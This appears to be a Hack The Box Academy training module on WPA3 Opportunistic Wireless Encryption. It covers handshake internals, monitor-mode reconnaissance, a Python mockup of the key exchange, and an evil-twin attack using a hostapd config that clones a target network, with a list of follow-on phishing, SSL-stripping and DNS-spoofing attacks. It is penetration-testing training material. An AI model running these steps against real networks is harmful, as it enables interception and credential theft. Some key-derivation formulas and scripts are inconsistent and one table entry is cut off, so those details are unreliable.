<!-- htb-academy-module: 304 -->

# Wi-Fi Protected Access 3 Overview


---

Over the years, weaknesses in legacy wireless security protocols like WEP, WPA, and WPA2 led to the need for a more resilient standard. `Wi-Fi Protected Access 3 (WPA3)` was developed to address these concerns and provide stronger protections in modern wireless environments. The protocol was introduced by the [Wi-Fi Alliance](https://www.wi-fi.org/who-we-are) following years of research and collaboration aimed at improving network security.

As with any new standard, however, WPA3 introduced its own set of challenges. Since its release, researchers such as `Mathy Vanhoef` and `Eyal Ronen` have uncovered several vulnerabilities in the protocol. Some of these can be exploited over-the-air without association, requiring a shift in how WPA3 networks are assessed and targeted compared to earlier generations.

---

### WPA3 Authentication Methods

WPA3 authentication comes in three main types, each designed for different use cases.

1. `WPA3-Open (OWE)`
2. `WPA3-Personal (SAE)`
3. `WPA3-Enterprise`


![Flowchart of WiFi Security: WiFi Authentication Types include WEP, WPA, WPA2, and WPA3. WPA3 branches into WPA3-Open (Opportunistic Wireless Encryption), WPA3-Personal (Simultaneous Authentication of Equals), and WPA3-Enterprise.](images/module-304-001.png)


`WPA3-OWE (Opportunistic Wireless Encryption)` is a protocol introduced as part of the WPA3 standard. Aimed at improving the security of open Wi-Fi networks, it uses Diffie-Hellman key exchange to generate unique session keys and enables encrypted connections without requiring a password. 

`WPA3-SAE (WPA3-Personal)` replaces WPA2's Pre-Shared Key (PSK) with a more secure handshake that's resistant offline attacks. It dynamically generates session-specifc encryption keys, preventing attackers from deriving passwords through captured data.

`WPA3-Enterprise` does not bring significant advancements for the enterprise sector, aside from an optional 192-bit security mode. In its mandatory configuration, it's essentially an extension of WPA2-Enterprise with the primary addition being support for Protected Management Frames (PMF). Beyond that, there are no major changes. 

There are also different flavors of the main authentication types.


| <b>Variant</b>	|	 <b>Purpose</b>	|	 <b>Backward Compatibility</b> |
| ----------- | ----------- | ----------- |
| `WPA3-Open (OWE)` | Provides encryption for open (passwordless) networks without authentication.	 | None	 |
| `WPA3-Open Transition Mode`			|	Allows clients without WPA3 support to still connect to open networks (unencrypted). |	Legacy open (unencrypted) networks |
| `WPA3-Personal (SAE)` |	Replaces WPA2-PSK with SAE for stronger password-based authentication.	| None |
| `WPA3-Personal Transition Mode` |	Enables WPA2-Personal (PSK) devices to connect while gradually moving to WPA3-SAE.	| WPA2-Personal |
| `WPA3-Enterprise` |	Provides stronger enterprise-grade security with 802.1X/EAP.	| None| 
| `WPA3-Enterprise Transition Mode` |	Allows WPA2-Enterprise clients to connect alongside WPA3-Enterprise. | 	WPA2-Enterprise| 
| `WPA3-Enterprise 192-bit Security Mode` |	High-assurance mode using 192-bit cryptographic strength (for government/industry). | None|

As we delve into the various WPA3 attacks, these subcategories will be discussed in further detail.

---

### The Backing Standards of WPA3


WPA3, including its enterprise variants, builds upon several IEEE standards to improve both security and performance. One key requirement is [IEEE 802.11w](https://standards.ieee.org/ieee/802.11w/3736/), also known as `Protected Management Frames (PMF)`, which helps prevent deauthentication and disassociation attacks by encrypting and authenticating management frames.

WPA3 networks can also incorporate optional roaming enhancements defined in [IEEE 802.11k, 802.11v, and 802.11r](https://www.mist.com/documentation/802-11k-802-11r-802-11v/), which aim to improve client handoffs between access points. These features aren't always enabled, but during reconnaissance, it's possible to detect their presence through beacon or probe response analysis

- `802.11k (Radio Resource Management)`: Provides clients with a list of neighboring APs for more efficient roaming decisions.
- `802.11v (Power-Saving Features and BSS Transitions)`: Allows the network to manage client connections and suggest optimal APs.
- `802.11r (Fast transition roaming)`: Speeds up authentication during handoffs, reducing delays and preventing connection drops, which are crucial for real-time applications like voice over Wi-Fi.

---

In the upcoming sections, we will explore the vulnerabilities in WPA3 implementations and the ways to exploit them. To be successful, however, it's important we understand WPA3's core mechanisms at a deeper level: OWE, SAE, and the [Dragonfly handshake](https://wpa3.mathyvanhoef.com/).


# OWE Overview

---

[Opportunistic Wireless Encryption (OWE)](https://en.wikipedia.org/wiki/Opportunistic_Wireless_Encryption) was introduced to solve long-standing issues with traditional open Wi-Fi networks by adding encryption without requiring user authentication. It protects data in transit using a unique encryption key for each session, generated through a Diffie-Hellman key exchange and completed via the standard WPA four-way handshake. This approach prevents passive eavesdropping and represents a more secure alternative to legacy open networks.

Despite the improvements, OWE does not protect against rogue access points or evil twin attacks. Since it does not require passwords or identity verification, attackers can exploit this by setting up malicious access points and impersonating legitimate networks. While OWE is a step forward from conventional open networks, its [Transition Mode](https://www.wi-fi.org/system/files/Wi-Fi%20Enhanced%20Open%20specification%20v1.2.pdf#page=6) introduces the risk of downgrade attacks. Furthermore, the computational requirements for generating Diffie-Hellman parameters, especially at 2048-bit strength, can be high. In some scenarios, attackers can exploit this to cause denial of service through resource exhaustion.

To understand how OWE operates, it's helpful to break down the authentication and association process step by step:

1. `Authentication Request`: The client initiates the connection by sending an authentication request to the access point (AP)
2. `Authentication Response`: The AP replies with an authentication response.
3. `Association Request`: The client sends an association request that includes its Diffie-Hellman (DH) public key.
4. `Association Response`: The AP responds with its own DH public key in the association response.
5. `Key Derivation`: Both the client and the AP use each other’s DH public keys to independently compute a shared secret. This shared secret is used to derive the Pairwise Master Key (PMK), which functions similarly to a pre-shared key in traditional WPA2.
6. `Four-Way Handshake`: With the PMK established, the client and AP proceed with the standard four-way handshake to confirm key integrity and establish encryption for the session.


![Flowchart of Client and AP communication: Authentication Request, Authentication Response, Association Request and Response with Diffie-Hellman Public Key, 4-Way Handshake. Both derive PMK.](images/module-304-003.png)

---

### Generating the Pairwise Master Key (PMK) in OWE

During the OWE authentication process, both the client and the access point (AP) independently generate their own Diffie-Hellman (DH) key pairs comprising a private key and a corresponding public key. These keys are used to derive a shared secret, which serves as the basis for generating the Pairwise Master Key (PMK) used in session encryption.

The shared (common) secret is computed using the standard DH formula:

`Shared Secret = g^(xy) mod p`

- `g`: Generator value (a constant for the group)
- `p`: A large prime number, defining the MODP group
- `x`: The private DH key of one party
- `y`: The public DH key of the other party

The process to derive the PMK can be summarized in four steps.

1. `Client Key Generation`: The client generates Diffie-Hellman (DH) parameters, creates a key pair, and includes its DH public key in the association request.

2. `Access Point Key Generation`: The AP, upon receiving the request, generates its own DH parameters, producing a private and public key. It sends the DH public key to the client in the association response.

3. `Shared Secret Derivation`: Both sides compute the same shared secret using their private key and the other party's public key. Thanks to the DH algorithm, both arrive at the same value without sending the actual secret.

	- Client: `Shared Secret = g^(xy)`
	- Access Point: `Shared Secret = g^(xy)`
	
4. `PMK Generation`: Using the shared secret, both parties derive the PMK.
	- Client: `PMK = HMAC-SHA256(Shared Secret, "OWE Key Generation" || Nonces || MAC Addresses)`
	- Access Point: `PMK = HMAC-SHA256(Shared Secret, "OWE Key Generation" || Nonces || MAC Addresses)`


The PMK is then used in the standard four-way handshake to generate session keys and establish an secure connection between the client and access point.

---


### The OWE Handshake

The OWE handshake begins similarly to traditional WPA2, utilizing a four-way exchange to derive and confirm encryption keys.

![Flowchart of Client and AP communication: Message One (Anonce), Message Two (Snonce and MIC), Message Three (Anonce, MIC, GTK, IGTK), Message Four (MIC). Both derive PTK.](images/module-304-002.png)

The first two messages are responsible for generating the Pairwise Transient Key (PTK), which protects all subsequent communication.


#### Message 1: Access Point → Client

The access point (AP) sends a randomly generated value known as the Anonce (Authenticator Nonce). This value is included in the key derivation process to help produce a session-specific encryption key.


#### Message 2: Client → Access Point

In response, the client generates its own Snonce (Supplicant Nonce) and sends it to the AP along with a Message Integrity Code (MIC). This MIC ensures that the message has not been tampered with during transmission.

At this point, both the AP and client have the following:

- Shared Secret (from the Diffie-Hellman key exchange)
- Anonce (from the AP)
- Snonce (from the client)

These values are then used by both parties to independently derive the Pairwise Transient Key (PTK) using the following formula:

`PTK = HMAC-SHA256(Shared Secret | "OWE PTK" | Min(Anonce, Snonce) | Max(Anonce, Snonce)`

The inclusion of both nonces and the shared secret ultimately produce a PTK that's unique, and resistant to replay attacks or interception.

#### Message 3: Access Point → Client

After verifying the MIC from the client's response (Message 2) and confirming that both sides have derived the same PTK, the access point prepares to install keys and deliver group key material. Once confirmed, the AP generates the `Group Temporal Key (GTK)` as well as the `Integrity Group Temporal Key (IGTK)`.  

The GTK is used to encrypt broadcast and multicast traffic. In OWE, the AP derives it using the formula: 

`GTK = HMAC-SHA256(PMK, "OWE Group Key", Client Mac, AP Mac, Group Nonce, Pairwise Nonce)`. 

The IGTK, on the other hand, is a requirement of the WPA3 standard used to prevent management frame injection:

`IGTK = HMAC-SHA256(PMK, "OWE Integrity Group Key", Client MAC, AP MAC, Group Nonce)`

But before it can be transmitted to the client, it is normally encrypted using AES: 

`Encrypted IGTK = AES-CCM(GTK, nonce, IGTK, AP Mac/Client MAC)`

The AP then sends Message 3 to the client, encrypted using the previously derived Pairwise Transient Key (PTK). This message contains:

- Encrypted GTK
- Encrypted IGTK
- A new MIC for verification


#### Message 4: Client → Access Point

Upon receiving Message 3, the client decrypts it using its locally computed PTK. It verifies the integrity of the message, confirms the MIC, and extracts the GTK and IGTK. If everything checks out, the client sends a final acknowledgment (Message 4) to the AP, also secured using the PTK.

At this point, both parties have authenticated each other, agreed on a shared PMK and PTK, and successfully exchanged/verified group keys. Immediately after this exchange, secure, encrypted communication begins.

---

### Other Relevant Keys

It's important to note that that there are other keys and integrity checks utilized during handshake, though we won't be covering them in detail this module. These are the MIC, KCK, KEK, and KTK. 

| Key/Integrity Check | Description |
| ----------- | ----------- |
| `MIC (Message Integrity Check)` | This integrity check is used to protect against message tampering. |
| `KCK (Key Confirmation Key)` | This is used to encrypt unicast  |
| `KEK (Key Encryption Key)` | This is used to encrypt the GTK and IGTK in transit. |
| `KTK (Key-stream Transmit Key)` | This is used to generate a stream of keys that are used for encrypting and decrypting multicast and broadcast frames.` |


Luckily, all of these other keys can be represented similarly.

`MIC = HMAC-SHA-256(PMK, "OWE Key MIC" | AP_Mac | Station_Mac)`

`KCK = HMAC-SHA-256(PMK, "OWE Key KCK" | AP_Mac | Station_Mac)`

`KEK = HMAC-SHA-256(PMK, "OWE Key KEK" | AP_Mac | Station_Mac)`

`KTK = HMAC-SHA-256(PMK, "OWE Key KTK" | AP_Mac | Station_Mac)`

---

## Moving On

While OWE offers strong encryption from a cryptographic perspective, it lacks identity verification. Since authentication relies solely on MAC addresses, OWE remains vulnerable to evil twin and rogue access point attacks. Incidentally, these kinds of attacks will be a major focus as we progress through the module.


# OWE Reconnaissance

---

In the context of Wi-Fi pentesting, reconnaissance refers to the discovery of nearby SSIDs, BSSIDs, channels, clients, and the exact security capabilities advertised. When it comes to WPA3, the enumeration of an AP's capabilities is key. It's what informs our decision making as the attacker, and like we touched on in the previous section, much of the information we want can be found within captured beacon frames or the handshake. With this in mind, let's do some reconnaissance against an OWE network.

We start by enabling monitor mode the wireless interface of our choosing. 

```shell
sudo airmon-ng start wlan0

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    559 NetworkManager
    798 wpa_supplicant

PHY     Interface       Driver          Chipset

phy0    wlan0           rt2800usb       Ralink Technology, Corp. RT2870/RT3070
                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)
                (mac80211 station mode vif disabled for [phy0]wlan0)
```

Once monitor mode is enabled, we run a general scan using Airodump-ng to identify SSID, BSSID, and channel of the AP we're going to attack. 

```shell
sudo airodump-ng wlan0mon

CH  4 ][ Elapsed: 12 s ]

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D6:3D:EB:29:D5  -47        5        0    0   1   54   WPA3 CCMP   OWE  HTB-OWE                            

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

```


After identifying our target, we narrow the scan to focus exclusively on the AP and use the `-w` flag to capture and save traffic for further analysis.

```shell
sudo airodump-ng -c 1 --bssid a6:89:f8:b8:78:da wlan0mon -w owe

CH  1 ][ Elapsed: 12 s ][ 1234-56-78 12:34 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

A6:89:F8:B8:78:DA  -50  86      147        0    0   1   11   WPA3 CCMP   OWE  HTB-Guest     
```

WPA3 networks use `management frame protection` to prevent deauthentication attacks, so we must rely on passive methods (e.g., waiting for a client to connect or reconnect) in order to capture the handshake. 

```shell
CH  1 ][ Elapsed: 18 s ][ 1234-56-78 12:34 ][ WPA handshake: A6:89:F8:B8:78:DA 

BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

A6:89:F8:B8:78:DA  -50 100      183      553    0   1   11   WPA3 CCMP   OWE  HTB-Guest     

BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

A6:89:F8:B8:78:DA  3E:C2:CC:02:21:08  -10   11 - 1      1      607  EAPOL
```

When a handshake is captured, Wireshark can be used to inspect the beacon frames and handshake messages. These frames in particular contain a goldmine of information for OWE networks.

```shell
sudo -E wireshark owe-01.cap
```

Once Wireshark launches, we can use the following display filter to isolate beacon frames:

`(wlan.fc.type == 0) && (wlan.fc.type_subtype == 0x08)`

![Wireshark capture filter: WLAN frame type 0, subtype 0x08. Entry: No. 2, Time 0.001573, Source a6:89:f8:b8:78:da, Destination Broadcast, Protocol 802.11, Length 94. Info: Beacon frame, SN=1298, FN=0, Flags=........, BI=100, SSID=HTB-Guest.](images/module-304-009.png)

![Wireshark details for IEEE 802.11 Wireless Management: SSID HTB-Guest, Supported Rates 1, 2, 5.5, 11 Mbps, Current Channel 1. RSN Information: Group Cipher Suite AES, Pairwise Cipher Suite AES, AKM Suite Opportunistic Wireless Encryption. Management Frame Protection Required: True.](images/module-304-008.png)

Under the tabs labeled `IEEE 802.11 Management → Tagged Parameters → RSN Information`, we should be able to find `Auth Key Management` and `RSN Capabilities`. In example above, these elements indicate that the network supports OWE and enforces management frame protection.  Given this discovery, deauthentication attacks are unlikely to succeed. However, we could still attempt to set up a honeypot in the hopes of attracting clients. We'll explore this in more detail later.

For OWE access points in `Transition Mode`, an additional tag will be present: `"Vendor Specific: Wi-Fi Alliance: OWE Transition Mode"`. Here, we will find the ESSID, BSSID, and other relevant information. 

![Wireshark details: Vendor Specific Wi-Fi Alliance, OWE Transition Mode. Tag Length 20, OUI 50:6f:9a, BSSID aa:bb:cc:dd:ee:ff, SSID HTB-Guest.](images/module-304-007.png)

---

### Inspecting The Handshake

In OWE networks, an association request contains data used in the Diffie-Hellman key exchange. We can locate these frames in Wireshark using the following display filter:

`eapol or ((wlan.fc.type == 00) && (wlan.fc.type_subtype == 0x00) or (wlan.fc.type_subtype == 0x01))`

This filter captures EAPOL frames along with management frames of subtype 0x00 and 0x01, which correspond to association request and association response frames, respectively.

![Wireshark capture filter: EAPOL or WLAN frame type 0, subtype 0x00. Entries: No. 795-807, Source IntelCor_af:eb:91, Destination aa:bb:cc:dd:ee:ff. Protocols: 802.11, EAPOL. Info: Association Request, Key Messages 1 to 4 of 4. SSID HTB-Guest.](images/module-304-006.png)

If we inspect an association request and expand the `Tagged parameters` section, we may find an `Extended Tag`. Inside this tag the client's Diffie-Hellman public key, which is sent to the access point.

![Wireshark details for IEEE 802.11 Wireless Management: SSID HTB-Guest, Supported Rates 1, 2, 5.5, 11 Mbps, Power Capability Min 0, Max 14. Supported Channels, RSN Information, OWE Diffie-Hellman Parameter with 256-bit random ECP group. Public Key: c76f6e82aad27c32a00b1967e890e9b264e92843299f3b8504b824bc8f3cafb6.](images/module-304-005.png)

Conversely, examining an associate response reveals the public key of the access point, which is sent back to the client.

![OWE Diffie-Hellman Parameter: Element ID Extension 255, Tag Length 34, 256-bit random ECP group. Public Key: 4373bfb81fc7d088ec8fa9b06eefcd2e30d396eb649732642a8a346ff18b96e8.](images/module-304-004.png)

Realistically, it isn't feasible for us to try to crack the client or AP's private keys. Instead we would lean towards other attack vectors, such as deploying a rogue access point or abusing the Transition Mode BSSID. 


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> Some of the preliminary steps of reconnaissance, such as enabling monitor mode, will not be explicitly shown moving forward. It is assumed the student is familiar with the Aircrack-ng suite and fluent at reading Airodump-ng scan results.
</div>
<br>

---

## Moving On

In the next section, we will explore how OWE operates by recreating the algorithm in Python.


# Recreating Handshake Steps in Python

---

To understand why cracking an OWE handshake is impractical, we'll recreate the process in Python. This section walks through each phase of the handshake to demonstrate how secure key generation and exchange work in OWE. 

We'll begin by running `cert_generator.py` to generate the necessary cryptographic keys and parameters.

```python
import os

# Temporarily Making the Two Diffie Hellman Parameter Files for the simulated AP and client
# We will add additional threads to speed up this process
# Although it is recommended to use 3072 bits in OWE, we will utilize 1024 to save our script some time.

os.system('openssl dhparam -out sharedparams.pem 1024')
print('all finished generating shared dh parameters file')
print('-------------------------------------------')

# Now we are going to compute the key pairs
os.system('openssl genpkey -out apdhkey.pem -paramfile sharedparams.pem')
os.system('openssl genpkey -out cldhkey.pem -paramfile sharedparams.pem')
print('all finished generating key pair files')
print('-------------------------------------------')

# Then we can compute the private keys for both the AP and the client
os.system('openssl pkey -in apdhkey.pem  -out apdhprivkey.pem')
os.system('openssl pkey -in cldhkey.pem -out cldhprivkey.pem')
print('all finished generating private key files')
print('-------------------------------------------')

# Then we can compute the public keys for the AP and the client
os.system('openssl pkey -in apdhprivkey.pem -pubout -out apdhpubkey.pem')
os.system('openssl pkey -in cldhprivkey.pem -pubout -out cldhpubkey.pem')
print('all finished generating public key files')
print('-------------------------------------------')
```


```shell
python cert_generator.py

Generating DH parameters, 1024 bit long safe prime, generator 2
This is going to take a long time
...........+....................................+................................+..+...............................................................................+...................................................................................................................................................................................+...............................................+...............+...................................................................................................................+............................................................................+..............................+..............................+...........................................++*++*++*++*++*
all finished generating shared dh parameters file
-------------------------------------------
all finished generating key pair files
-------------------------------------------
all finished generating private key files
-------------------------------------------
all finished generating public key files
-------------------------------------------
```

After running the script, a set of `.pem` files will appear in the working directory. In OWE, the client and access point require identical Diffie-Hellman parameters, so that the same shared secret can be derived. We can witness this behavior when we execute `sharedsecret.py`, shown below. 

```python
import os
import hashlib
from cryptography.hazmat.primitives.serialization import load_pem_private_key, load_pem_public_key
from cryptography.hazmat.primitives.asymmetric import dh

# We need to load the Client's Private Key
with open('cldhprivkey.pem', 'rb') as f:
    client_private_key = load_pem_private_key(f.read(), password=None)

# Then we load the Client's Public Key
with open('cldhpubkey.pem', 'rb') as f:
    client_public_key = load_pem_public_key(f.read())
 
# Then we load the AP's Public Key 
with open('apdhpubkey.pem', 'rb') as f:
    ap_public_key = load_pem_public_key(f.read())

# Then we load the AP's Private Key
with open('apdhprivkey.pem', 'rb') as f:
    ap_private_key = load_pem_private_key(f.read(), password=None)

# Then we need to set our DH Parameters from the private keys
cl_params = client_private_key.parameters()
ap_params = ap_private_key.parameters()

# Then we can compute the shared secret for the client
cl_shared_key = client_private_key.exchange(ap_public_key)
cl_shared_secret = hashlib.sha256(cl_shared_key).digest()

# Of course shortly followed by the AP's shared secret
ap_shared_key = ap_private_key.exchange(client_public_key)
ap_shared_secret = hashlib.sha256(ap_shared_key).digest()

# Then finally we can print these to compare them, they should be identical
print("Client shared secret:", cl_shared_secret.hex())
print("AP shared secret:", ap_shared_secret.hex())
```

```shell
python sharedsecret.py 

Client shared secret: e9ac38855b53181eb67066f5d0f57a900aab55a0a4326027a91670357cc57688
AP shared secret: e9ac38855b53181eb67066f5d0f57a900aab55a0a4326027a91670357cc57688
```

As we can see, the derived shared secrets are the same for both the client and access point. These values effectively act as a substitute for the traditional Pre-Shared Key (PSK) in the OWE framework. It's imperative that these shared secrets be symmetric, since any mismatch will prevent the successful completion of the handshake.

Next, we proceed to the creation of the Pairwise Master Key (PMK). Before running the `pmk_generator.py` script, the `shared_secret_hex` variable must be updated with the previously generated shared secret.

```python
import hashlib
import hmac

# We can get this shared secret from our previous script
shared_secret_hex = 'e9ac38855b53181eb67066f5d0f57a900aab55a0a4326027a91670357cc57688'

# convert shared secret to bytes
shared_secret = bytes.fromhex(shared_secret_hex)

# We can derive our PMK using the SHA256 function
pmk = hashlib.sha256(shared_secret).digest()
print("PMK:", pmk.hex())

# Some example Values for our PTK derivation process
aa = b"48:54:42:2d:47:75:65:73:74"  # Hex Representation of SSID HTBGuest
sa = b"70:61:73:73:77:6f:72:64:31:32"  # This is the salt, aka hex form of password123
ap = aa # We can set this to the same value as our aa value
label = b"OWE Key Derivation" # This is the label we need in our algorithm
context = b""
length = 64 # We define the length here of our example PTK

data = aa + sa + ap #Finally we concatenate :)

ptk = hmac.new(pmk, label + context + data, hashlib.sha256).digest()[:length]
print("PTK:", ptk.hex()) #Finally we should have produced a solid example PTK
```

```shell
python pmk_generator.py

PMK: dbbae58173b0f717ff1df36edf32f9ea055d09c3de727be1ff8230bcfb8054fe
PTK: b876164a68742999e426c270eec794e522af379af42e29e6076a44bc412f2843
```

At this stage, we've successfully derived the Pairwise Master Key (PMK) and Pairwise Transient Key (PTK), all from the same shared secret. In OWE, each session is unique, resulting in different encryption keys for every connection. 

---

### Full Mockup of Key Exchange 

This entire process can be observed by running the `fullmockup.py` script. Shown below, it combines the functionality of the three previously discussed scripts, and showcases the dynamic generation of session-specific keys in OWE.


```python
import os
import hashlib
import hmac
from cryptography.hazmat.primitives.serialization import load_pem_private_key, load_pem_public_key
from cryptography.hazmat.primitives.asymmetric import dh

# First we undergo generation of our certs using the same DH params, in the real world these are set to a standard
os.system('openssl dhparam -out sharedparams.pem 1024')
print('all finished generating shared dh parameters file')
print('-------------------------------------------')
# Computation of the keypairs
os.system('openssl genpkey -out apdhkey.pem -paramfile sharedparams.pem')
os.system('openssl genpkey -out cldhkey.pem -paramfile sharedparams.pem')
print('all finished generating key pair files')
print('-------------------------------------------')
# Computation of the private keys
os.system('openssl pkey -in apdhkey.pem  -out apdhprivkey.pem')
os.system('openssl pkey -in cldhkey.pem -out cldhprivkey.pem')
print('all finished generating private key files')
print('-------------------------------------------')
# Computation of the public keys
os.system('openssl pkey -in apdhprivkey.pem -pubout -out apdhpubkey.pem')
os.system('openssl pkey -in cldhprivkey.pem -pubout -out cldhpubkey.pem')
print('all finished generating public key files')
print('-------------------------------------------')

# Now we are going to compute the shared secret for both the access point and client
# First, we load in the client's private and public keys
with open('cldhprivkey.pem', 'rb') as f:
    client_private_key = load_pem_private_key(f.read(), password=None)
with open('cldhpubkey.pem', 'rb') as f:
    client_public_key = load_pem_public_key(f.read())
# Then we load the AP's private and public keys 
with open('apdhpubkey.pem', 'rb') as f:
    ap_public_key = load_pem_public_key(f.read())
with open('apdhprivkey.pem', 'rb') as f:
    ap_private_key = load_pem_private_key(f.read(), password=None)
# Then we need to set our DH Parameters from the private keys
cl_params = client_private_key.parameters()
ap_params = ap_private_key.parameters()
# Then we can compute the shared secret for the client
cl_shared_key = client_private_key.exchange(ap_public_key)
cl_shared_secret = hashlib.sha256(cl_shared_key).digest()
# Of course shortly followed by the AP's shared secret
ap_shared_key = ap_private_key.exchange(client_public_key)
ap_shared_secret = hashlib.sha256(ap_shared_key).digest()
# Then finally we can print these to compare them, they should be identical
print("Client shared secret:", cl_shared_secret.hex())
print("AP shared secret:", ap_shared_secret.hex())

# Finally we can compute the PMK and PTK using the shared secret

shared_secret_hex = cl_shared_secret.hex()
# convert shared secret to bytes
shared_secret = bytes.fromhex(shared_secret_hex)
# We can derive our PMK using the SHA256 function
pmk = hashlib.sha256(shared_secret).digest()
print("PMK:", pmk.hex())

# Some example Values for our PTK derivation process
aa = b"48:54:42:2d:47:75:65:73:74"  # Hex Representation of SSID HTBGuest
sa = b"70:61:73:73:77:6f:72:64:31:32"  # This is the salt, aka hex form of password123
ap = aa # We can set this to the same value as our aa value
label = b"OWE Key Derivation" # This is the label we need in our algorithm
context = b""
length = 64 # We define the length here of our example PTK

data = aa + sa + ap #Finally we concatenate :)

ptk = hmac.new(pmk, label + context + data, hashlib.sha256).digest()[:length]
print("PTK:", ptk.hex()) #Finally we should have produced a solid example PTK
os.system('rm *.pem') #Cert cleanup
```

Before proceeding, we'll want to clean up the DH Pem files from earlier.

```shell
rm *.pem
```

Then, we will run the script.

```shell
python fullmockup.py 

Generating DH parameters, 1024 bit long safe prime, generator 2
This is going to take a long time
...........................+.............+............................+......................................................................+..............+..+.+........+....................................................+...........................................+...........................................................<snip>
all finished generating shared dh parameters file
-------------------------------------------
all finished generating key pair files
-------------------------------------------
all finished generating private key files
-------------------------------------------
all finished generating public key files
-------------------------------------------
Client shared secret: 94dcaba58bafd49f51a54353e538a06ff02900c0a1b94fe986f8ebacf3e9b44b
AP shared secret: 94dcaba58bafd49f51a54353e538a06ff02900c0a1b94fe986f8ebacf3e9b44b
PMK: 1a25d80b0dabff18dee1365578a3126935ba1334dd05d64e02329db6940bf127
PTK: 02674f27758982f0c354e5d6fa8bfae2ef95d782d405f3e47d4521936a2ba045
```

Then, we will run the script once.

```shell
python fullmockup.py 

Generating DH parameters, 1024 bit long safe prime, generator 2
This is going to take a long time
..................................+................................................................................+............+............................................................................................................................................+............................................+......+..<snip>
all finished generating shared dh parameters file
-------------------------------------------
all finished generating key pair files
-------------------------------------------
all finished generating private key files
-------------------------------------------
all finished generating public key files
-------------------------------------------
Client shared secret: 3e0442fd7c3c395474c696ac5b999f5ffe90303dccd902bb09c3d0bca7f3b90f
AP shared secret: 3e0442fd7c3c395474c696ac5b999f5ffe90303dccd902bb09c3d0bca7f3b90f
PMK: 974351d5c91a4012d6a57dfaf134869a6db7c0d3acd81e9f1956cb38977887e7
PTK: 3f15e913a8efe6bed094ebebbbfee52da353547d453409c0da7a1e5399c096a7
```

Each time we run `fullmockup.py`, the shared secret, PMK, and PTK values change, along with all subsequent session and encryption keys. This per-session randomness is a core strength of OWE, making it highly resistant to offline cracking and replay attacks.

Therefore, before attempting any engagement against a live OWE network, it's important to assess the broader environment. Consider the following questions:

1. `Is Management Frame Protection (MFP) enabled and required? (Determined via beacon frame analysis)`
2. `Is the network operating in transition mode? If so, what are the BSSID and channel of the legacy open network?`
3. `Is active testing worthwhile, or should the focus shift to post-exploitation strategies?`

These factors will help shape the overall approach. In the next section, we'll look at how OWE networks can still be targeted using rogue access points and evil twin attacks. Since beacon frames remain unprotected, tools like hostapd-mana or similar methods can be used to lure clients into connecting to a malicious AP.


# OWE Evil Twin Attack

---

Now that we've familiarized ourself with the handshake process, we'll discuss how to carry out an Evil Twin attack against an OWE Wi-Fi network. While OWE offers strong encryption, it does not include any form of identity verification. Since authentication relies solely on MAC addresses, there is nothing to stop attackers from deploying an Evil Twin and impersonating the legitimate network. This in turn can trick clients into connecting to the malicious AP, opening the door to Man-in-the-Middle (MITM) attacks.

Once a client associates with our rogue access point, several attacks become available:

- `Phishing Pages`: Redirect the client to a phishing page that mimics the legitimate login portal. This can trick users into entering their credentials, which we can then capture.
- `Fake Captive Portal`: Set up a fake captive portal that requests login credentials, often used in public Wi-Fi networks, to capture usernames and passwords.
- `SSL Stripping`: Downgrade HTTPS connections to HTTP, allowing us to intercept and read unencrypted data sent by the client.
- `Packet Sniffing`: Capture and analyze all traffic between the client and the internet, extracting sensitive information such as session cookies, passwords, and personal data.
- `DNS Spoofing`: Redirect the client's DNS requests to a malicious server, leading them to fake websites where further attacks can be executed.

---

### Enumeration

Imagine you are conducting a wireless penetration test, performing reconnaissance, when Airodump-ng produces the following:

```shell
sudo airodump-ng wlan0mon -w WPA

 CH  1 ][ Elapsed: 24 s ][ 2025-08-23 23:47 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 
                                         
 D4:41:3D:EB:29:D5  -28   0       19        0    0   4   54   WPA3 CCMP   OWE  HackMe

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro

 D4:41:3D:EB:29:D5  32:96:11:9e:54:0a  -29    0 -11      0        6
```

Based on the output, we would take note of several key details.

- `BSSID`: D4:41:3D:EB:29:D5  
- `SSID`: HackMe  
- `Channel`: 4  
- `Authentication Type`: OWE  

Since OWE uses open authentication and doesn't require a password to connect, the details we've gathered are sufficient to begin configuring our rogue access point. But before we move on, we need to inspect the beacon frames in Wireshark. 

```shell
sudo -E wireshark WPA-01.cap
```

Under the `RSN Information` element, we can check the `RSN Capabilities` field to determine whether Management Frame Protection (MFP) is enabled.

![Wireshark details for IEEE 802.11 Wireless Management: SSID HackMe, Supported Rates 1, 2, 5.5, 11, 6, 9, 12, 18 Mbps, Current Channel 4. RSN Information: Group Cipher Suite AES, Pairwise Cipher Suite AES, AKM Suite Opportunistic Wireless Encryption. Management Frame Protection Required: True.](images/module-304-010.png)

As shown in the screenshot above, since MFP is enabled, deauthentication attacks against clients aren't possible. 

---

### Performing the Attack

The first step is to create and configure the hostapd configuration file `hostapd.conf`. This file defines the parameters for our fake AP so that it closely mimics the legitimate one. Below is an example configuration.

```config
interface=wlan1
ssid=HackMe
bssid=D4:41:3D:EB:29:D5
channel=4
ieee80211w=2
wpa=2
wpa_key_mgmt=OWE
rsn_pairwise=CCMP
```

Key parameters in the above configuration file include:

- `SSID`: Set to match the target AP
- `Channel`: Set to match the target AP
- `Authentication`: WPA3-OWE (wpa_key_mgmt=OWE)
- `ieee80211w`: Management Frame Protection (1=optional, 2=required)


Since we explicitly defined the `BSSID` of the target AP inside the config file, the interface hosting the rogue AP will automatically assume this MAC address. Therefore, we don't need to manually change the MAC. Once  configuration file is created, we can launch our rogue AP.

```shell
sudo hostapd hostapd.conf

rfkill: Cannot open RFKILL control device
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
```

At this point, any client device that attempts to connect to `HackMe` may unknowingly associate with our rogue AP.

